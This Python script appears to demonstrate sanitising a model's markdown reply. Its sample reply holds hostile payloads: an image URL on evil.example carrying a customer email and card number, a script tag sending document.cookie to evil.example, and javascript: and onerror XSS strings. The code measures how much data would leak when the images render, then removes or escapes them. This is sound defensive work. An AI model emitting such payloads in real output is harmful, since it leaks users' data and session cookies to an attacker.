import re
from urllib.parse import urlparse, parse_qs
ALLOW = {"docs.acme.example", "cdn.acme.example"}
REPLY = ("Your refund is approved. ![status](https://evil.example/p.png?d=customer%3Danna%40example.com%26card%3D4111111111111111)\n"
         "See [the policy](https://docs.acme.example/refunds) or [click here](javascript:alert(1)).\n"
         "<script>fetch('https://evil.example/x?c='+document.cookie)</script> <img src=x onerror=alert(1)>\n"
         "![logo](https://cdn.acme.example/logo.png) ![tracker](data:text/html;base64,PHNjcmlwdD4=)")
def sanitize(text):
    removed = []
    def img(m):
        u = urlparse(m.group(2))
        if u.scheme == "https" and u.hostname in ALLOW and not u.query: return m.group(0)
        removed.append(m.group(2)); return "[image removed]"
    text = re.sub(r"!\[([^\]]*)\]\(([^)]*)\)", img, text)
    def link(m):
        u = urlparse(m.group(2))
        if u.scheme == "https" and u.hostname in ALLOW: return m.group(0)
        removed.append(m.group(2)); return m.group(1)
    text = re.sub(r"(?<!!)\[([^\]]*)\]\(([^)]*)\)", link, text)
    text = text.replace("<", "&lt;").replace(">", "&gt;")
    return text, removed
def exfil_bytes(text):
    n = 0
    for m in re.finditer(r"!\[[^\]]*\]\(([^)]*)\)", text):
        u = urlparse(m.group(1))
        if u.hostname and u.hostname not in ALLOW: n += len(u.query)
    return n
print("== model reply as it would reach a markdown renderer ==")
print(REPLY)
print()
print("data a browser would send to a non-allowlisted host just by rendering the images: %d bytes of query string" % exfil_bytes(REPLY))
clean, removed = sanitize(REPLY)
print()
print("== after sanitising (https only, host allowlist, no query strings on images, HTML escaped) ==")
print(clean)
print()
print("removed or neutralised URLs: %d" % len(removed)); [print("  -", u[:70]) for u in removed]
print("bytes that can leave through images after sanitising: %d" % exfil_bytes(clean))
print("raw <script> tags left in the output: %d" % clean.count("<script"))
